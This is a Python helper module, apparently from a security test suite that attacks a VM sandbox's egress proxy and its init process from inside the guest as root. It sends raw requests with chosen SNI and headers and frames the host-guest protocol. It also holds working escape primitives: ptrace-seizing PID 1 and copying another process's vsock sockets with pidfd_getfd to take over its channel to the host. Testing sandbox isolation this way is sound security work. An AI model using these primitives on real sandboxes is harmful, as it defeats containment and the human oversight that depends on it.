"""What the attacks have in common. It runs in the VM, as root, with nothing but Python's standard library."""

import ctypes
import json
import os
import socket
import ssl
import struct
import sys

GATEWAY = "198.18.0.1"
GUEST = "198.18.0.2"
KEY = os.environ.get("ANTHROPIC_API_KEY", "")
CRLF = "\r\n"
# How long an answer may take, in seconds.
PATIENCE = 4


def say(name, *what):
    print(name, *what, flush=True)


def tcp(address, port, timeout=10):
    return socket.create_connection((address, port), timeout)


def opens(address, port, timeout=3):
    """Whether a TCP connection comes about."""
    try:
        tcp(address, port, timeout).close()
        return True
    except OSError:
        return False


def tls(sni, connection=None, alpn=("http/1.1",), context=None):
    """TLS with this name in SNI, to the proxy, however the name resolves."""
    context = context or ssl.create_default_context()
    context.check_hostname = False
    context.set_alpn_protocols(list(alpn))
    return context.wrap_socket(connection or tcp(GATEWAY, 443), server_hostname=sni)


def answers(stream, limit=1 << 20):
    """Everything that comes back until the other side is done or silent."""
    stream.settimeout(PATIENCE)
    got = b""
    try:
        while len(got) < limit:
            more = stream.recv(65536)
            if not more:
                break
            got += more
    except OSError:
        pass
    return got.decode("latin-1")


def outcome(text):
    """What became of a request: the status, and who gave it."""
    head = text.split(CRLF + CRLF)[0]
    if not head.startswith("HTTP/1."):
        return "nothing"
    status = head.split(" ")[1]
    return status + (" moat" if "x-moat:" in head.lower() else "")


def raw(data, sni=None, port=443):
    """Sends bytes as they are, in TLS if there is an SNI. Returns the answer, empty if the connection was refused."""
    try:
        stream = tls(sni) if sni else tcp(GATEWAY, port)
        stream.sendall(data.encode("latin-1") if isinstance(data, str) else data)
        return answers(stream)
    except (OSError, ssl.SSLError):
        return ""


def request(method, url, headers=(), body=None, sni=None):
    """One request with exactly these headers, and the length if there is a body."""
    scheme, rest = url.split("://")
    host, path = rest.split("/", 1)
    lines = [f"{method} /{path} HTTP/1.1"]
    if not any(name.lower() == "host" for name, _ in headers):
        lines.append(f"Host: {host}")
    lines += [f"{name}: {value}" for name, value in headers]
    if body is not None:
        body = body.encode() if isinstance(body, str) else body
        lines.append(f"Content-Length: {len(body)}")
    head = CRLF.join(lines + ["Connection: close", "", ""]).encode("latin-1")
    if scheme == "http":
        return raw(head + (body or b""), port=80)
    return raw(head + (body or b""), sni=sni or host)


def attempt(name, *args, **kwargs):
    say(name, outcome(request(*args, **kwargs)))


# Frames of the protocol between the host and moat-init (docs/proto.md).
REQUEST, REPLY, DATA, STDERR, EOF, EXIT, CREDIT = range(1, 8)


def frame(kind, payload=b""):
    payload = json.dumps(payload).encode() if isinstance(payload, dict) else payload
    return struct.pack(">BI", kind, len(payload)) + payload


def read_frame(stream):
    def exactly(length):
        data = b""
        while len(data) < length:
            more = stream.recv(length - len(data))
            if not more:
                raise EOFError
            data += more
        return data

    kind, length = struct.unpack(">BI", exactly(5))
    return kind, exactly(length)


libc = ctypes.CDLL(None, use_errno=True)
PTRACE_SEIZE, PTRACE_INTERRUPT = 0x4206, 0x4207


def check(result):
    if result < 0:
        raise OSError(ctypes.get_errno(), os.strerror(ctypes.get_errno()))
    return result


def freeze(pid):
    """Stops all threads of a process for as long as this one lives. SIGSTOP does nothing to PID 1."""
    libc.ptrace.argtypes = [ctypes.c_long, ctypes.c_long, ctypes.c_void_p, ctypes.c_void_p]
    libc.ptrace.restype = ctypes.c_long
    for task in os.listdir(f"/proc/{pid}/task"):
        check(libc.ptrace(PTRACE_SEIZE, int(task), None, None))
        check(libc.ptrace(PTRACE_INTERRUPT, int(task), None, None))


def steal_vsock(pid):
    """Copies the vsock sockets of a process: those that listen, and those that are connected to the host."""
    pidfd_open, pidfd_getfd = 434, 438
    process = check(libc.syscall(pidfd_open, pid, 0))
    listening, connected = [], []
    for fd in os.listdir(f"/proc/{pid}/fd"):
        try:
            if not os.readlink(f"/proc/{pid}/fd/{fd}").startswith("socket:"):
                continue
        except OSError:
            continue
        copy = socket.socket(fileno=check(libc.syscall(pidfd_getfd, process, int(fd), 0)))
        if copy.family != socket.AF_VSOCK:
            copy.detach()
        elif copy.getsockopt(socket.SOL_SOCKET, socket.SO_ACCEPTCONN):
            listening.append(copy)
        else:
            connected.append(copy)
    return listening, connected
